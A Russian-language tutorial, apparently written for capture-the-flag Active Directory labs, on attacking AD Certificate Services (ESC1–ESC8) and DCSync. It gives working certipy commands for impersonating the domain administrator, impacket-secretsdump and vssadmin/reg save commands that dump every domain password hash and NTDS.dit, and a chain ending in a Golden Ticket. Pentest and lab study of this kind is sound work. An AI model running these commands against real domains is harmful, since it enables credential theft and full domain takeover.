# 02. ADCS (Active Directory Certificate Services) и DCSync

## 1. Почему ADCS — частый источник hard-находок

ADCS (служба сертификации AD, PKI внутри домена) массово присутствует в корпоративных сетях, часто настроена по умолчанию небезопасно, и уязвимости в ней (задокументированные как **ESC1-ESC8**, исследование от SpecterOps) дают путь к Domain Admin, который **не виден в классическом BloodHound без специального сборщика** — из-за этого такие уязвимости часто остаются "спрятанным" hard-путём в комнате.

### Базовая идея атаки на ADCS
Сертификат, выданный на пользователя/компьютер, может использоваться **вместо пароля** для аутентификации через Kerberos (PKINIT). Если можно получить сертификат от имени администратора домена (через неправильно настроенный шаблон сертификата) — можно аутентифицироваться как администратор без знания его пароля.

---

## 2. Разведка ADCS

```bash
# certipy — основной инструмент для работы с ADCS
certipy find -u user1@domain.local -p password -dc-ip DC_IP -vulnerable
```
Показывает уязвимые шаблоны сертификатов (Certificate Templates) — что именно уязвимо, сразу помечено флагом типа `ESC1`.

---

## 3. ESC1 — самая частая находка

**Условие уязвимости:** шаблон сертификата разрешает:
- Обычному пользователю запрашивать сертификат
- **Указывать произвольное имя субъекта** (Subject Alternative Name, SAN) в запросе
- Шаблон предназначен для аутентификации (Client Authentication EKU)

Если всё это верно — любой пользователь может запросить сертификат, **указав в SAN имя администратора домена**, и получить действительный сертификат для аутентификации как администратор.

```bash
# Запрос сертификата с SAN = administrator
certipy req -u user1@domain.local -p password -dc-ip DC_IP \
  -target ca.domain.local -ca 'domain-CA' -template 'VulnerableTemplate' \
  -upn administrator@domain.local

# Аутентификация полученным сертификатом → получение TGT + NT-хеша администратора
certipy auth -pfx administrator.pfx -dc-ip DC_IP
```

---

## 4. Другие частые ESC-векторы (кратко, для узнавания в отчётах certipy)

| Векторы | Суть уязвимости |
|---|---|
| **ESC2** | Шаблон разрешает "Any Purpose" EKU — сертификат можно использовать для чего угодно, включая аутентификацию |
| **ESC3** | Шаблон настроен как "Certificate Request Agent" — позволяет запрашивать сертификаты **от имени других пользователей** |
| **ESC4** | У обычного пользователя есть избыточные права **на сам шаблон сертификата** (можно переписать его в уязвимый ESC1-подобный) |
| **ESC6** | Флаг CA `EDITF_ATTRIBUTESUBJECTALTNAME2` разрешает указывать SAN даже в шаблонах, которые формально этого не должны позволять |
| **ESC8** | NTLM relay к веб-интерфейсу регистрации сертификатов (Certificate Enrollment over HTTP) — сертификат для компьютерного аккаунта (в т.ч. DC) можно получить через relay-атаку |

**Общий подход:** `certipy find -vulnerable` делает всю тяжёлую разведывательную работу — задача атакующего понять **какой конкретно ESC** нашёлся и применить соответствующую команду `certipy req`/`certipy relay`.

---

## 5. DCSync — кража всех хешей домена

### Условие
Права **Replicating Directory Changes** и **Replicating Directory Changes All** на объект домена (обычно есть у Domain Admins, Enterprise Admins, и иногда ошибочно выданы другим учёткам/группам).

DCSync **имитирует поведение контроллера домена**, запрашивающего репликацию у другого DC — но легитимный DC отдаёт данные (включая хеши всех паролей) любому, у кого есть эти права, без дополнительной проверки, что запрашивающий — реально DC.

```bash
impacket-secretsdump domain.local/user1:password@DC_IP
```
Выводит NTLM-хеши **всех** пользователей домена, включая `krbtgt` (нужен для Golden Ticket, см. предыдущий файл) и Administrator.

### Как находится право на DCSync (обычно через BloodHound)
BloodHound показывает рёбра `GetChangesAll`/`GetChanges` — если твоя скомпрометированная учётка (напрямую или через членство в группе) имеет оба этих права на domain object, DCSync доступен.

---

## 6. Извлечение секретов локально (без DCSync, если получен полный доступ к конкретному DC)

```bash
# Прямой дамп NTDS.dit + SYSTEM с контроллера домена (если есть локальный доступ/SYSTEM на DC)
impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL

# Через vssadmin (Volume Shadow Copy) — обход блокировки файла NTDS.dit, пока он используется
vssadmin create shadow /for=C:
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\ntds.dit C:\ntds.dit
reg save HKLM\SYSTEM C:\SYSTEM
```

---

## 7. Практический порядок действий для hard AD-комнаты с ADCS

```
1. Обнаружить ADCS-сервер (порт 80/443 на сервере роли CA, или через certipy find -u ... -dc-ip)
2. certipy find -u user1@domain.local -p password -dc-ip DC_IP -vulnerable
3. Изучить вывод — найти ESC1/ESC4/ESC8 и т.п.
4. Применить соответствующий вектор (certipy req / certipy relay)
5. Получить сертификат/хеш администратора или компьютерного аккаунта DC
6. Если получен хеш DC → DCSync → krbtgt хеш → Golden Ticket → полный контроль домена
```

---

## 8. Сводная памятка инструментов для AD hard-комнат

| Задача | Инструмент |
|---|---|
| Сбор данных для BloodHound | `bloodhound-python`, SharpHound (на Windows) |
| Kerberoast/AS-REP roast | `impacket-GetUserSPNs`, `impacket-GetNPUsers` |
| Работа с ACL | PowerView (`Add-DomainObjectAcl`), `impacket-net`, `impacket-owneredit`, `impacket-dacledit` |
| RBCD | `impacket-rbcd`, `impacket-addcomputer` |
| Тикеты (Golden/Silver) | `impacket-ticketer`, Mimikatz |
| DCSync/дамп секретов | `impacket-secretsdump` |
| ADCS | `certipy` |
| Pass-the-Hash/Ticket | `impacket-psexec`, `impacket-wmiexec`, `evil-winrm -H` |
| Принуждение аутентификации (coercion) | PetitPotam, PrinterBug (SpoolSample), Coercer |
